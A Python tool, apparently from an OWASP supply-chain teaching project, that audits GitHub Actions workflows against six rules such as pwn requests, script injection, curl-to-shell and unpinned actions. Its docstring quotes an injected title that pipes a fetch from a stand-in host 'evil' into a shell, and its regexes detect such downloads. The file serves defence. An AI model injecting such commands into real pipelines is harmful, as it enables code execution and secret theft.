"""Audit a GitHub Actions workflow for the pipeline-integrity mistakes behind real supply-chain attacks.

Author: Animesh Kumar Dubey

Usage: ``python -m owasp_a08_fixed.ci_audit <workflow.yml> [...]``; exit code 1 when any rule
with severity ``error`` fires. Each rule is one documented attack:

* ``CI001`` ``pull_request_target`` plus a checkout of the pull request's head: the fork's code
  runs with the base repository's secrets and a write token ("pwn request").
* ``CI002`` ``${{ github.event.* }}`` text an outsider controls (titles, bodies, branch names)
  pasted into a ``run:`` script: a title such as ``a"; curl evil | sh; "`` becomes shell code.
* ``CI003`` ``curl ... | sh``: whatever the server returns today runs in the pipeline.
* ``CI004`` ``uses: owner/action@tag``: a tag can be moved to a malicious commit (as happened to
  tj-actions/changed-files in March 2025); a 40-character commit SHA cannot.
* ``CI005`` no top-level ``permissions:`` (or ``write-all``): every job gets the repository's default
  token, which may write everything in repositories and organizations older than February 2023.
* ``CI006`` a job that publishes a release without a build-provenance attestation, so nobody can
  check which commit and workflow produced the artifact.
"""

from __future__ import annotations

import re
import sys
from dataclasses import asdict, dataclass
from pathlib import Path

import yaml

UNTRUSTED = re.compile(
    r"\$\{\{\s*github\.(event\.(issue\.(title|body)|pull_request\.(title|body|head\.ref|head\.label)|"
    r"comment\.body|review\.body|head_commit\.message|commits\[[^\]]{0,20}\]\.message|pages\[[^\]]{0,20}\]\.page_name)"
    r"|head_ref)\s*\}\}")
DOWNLOADS = re.compile(r"(curl|wget)\b")
SHELL = re.compile(r"\s*(sudo\s+)?(ba|z)?sh\b")
PINNED = re.compile(r"^[^@]+@[0-9a-f]{40}$")
PUBLISHES = re.compile(r"gh release (create|upload)|softprops/action-gh-release|twine upload|npm publish|docker push")


@dataclass(frozen=True)
class Finding:
    rule: str
    severity: str
    job: str
    message: str


def _triggers(doc: dict) -> set[str]:
    on = doc.get("on", doc.get(True))  # YAML 1.1 reads a bare `on:` key as the boolean True
    if isinstance(on, str):
        return {on}
    return set(on or {})


def pipes_to_shell(script: str) -> bool:
    """``curl ... | sh`` on one line. Split at the pipes: one expression for all of it takes quadratic time."""
    parts = script.split("|")
    return any(SHELL.match(after) and DOWNLOADS.search(before.rsplit("\n", 1)[-1]) for before, after in zip(parts, parts[1:]))


def audit(doc: dict) -> list[Finding]:
    findings: list[Finding] = []
    triggers = _triggers(doc)
    perms = doc.get("permissions")
    if perms is None or perms == "write-all":
        findings.append(Finding("CI005", "error", "*", "no least-privilege top-level permissions"))
    for job_name, job in (doc.get("jobs") or {}).items():
        steps = job.get("steps") or []
        text = yaml.safe_dump(job)
        for step in steps:
            uses, run = step.get("uses", ""), step.get("run", "")
            if uses and not uses.startswith(("./", "docker://")) and not PINNED.match(uses):
                findings.append(Finding("CI004", "error", job_name, f"{uses} is not pinned to a commit SHA"))
            if uses.startswith("actions/checkout") and "pull_request_target" in triggers:
                ref = str((step.get("with") or {}).get("ref", ""))
                if "pull_request.head" in ref or "head_ref" in ref:
                    findings.append(Finding("CI001", "error", job_name,
                                            "pull_request_target checks out untrusted pull request code"))
            for match in UNTRUSTED.finditer(run):
                findings.append(Finding("CI002", "error", job_name, f"{match.group(0)} is interpolated into a shell script"))
            if pipes_to_shell(run):
                findings.append(Finding("CI003", "error", job_name, "downloads a script and pipes it to a shell"))
        if PUBLISHES.search(text) and "attest-build-provenance" not in text:
            findings.append(Finding("CI006", "error", job_name, "publishes a release without a provenance attestation"))
    return findings


def audit_file(path: Path) -> list[Finding]:
    return audit(yaml.safe_load(path.read_text(encoding="utf-8")))


def main(argv: list[str]) -> int:
    failed = False
    for name in argv:
        for f in audit_file(Path(name)):
            print(f"{name}: {f.rule} {f.severity} [{f.job}] {f.message}")
            failed |= f.severity == "error"
    return 1 if failed else 0


def as_dicts(findings: list[Finding]) -> list[dict]:
    return [asdict(f) for f in findings]


if __name__ == "__main__":
    raise SystemExit(main(sys.argv[1:]))
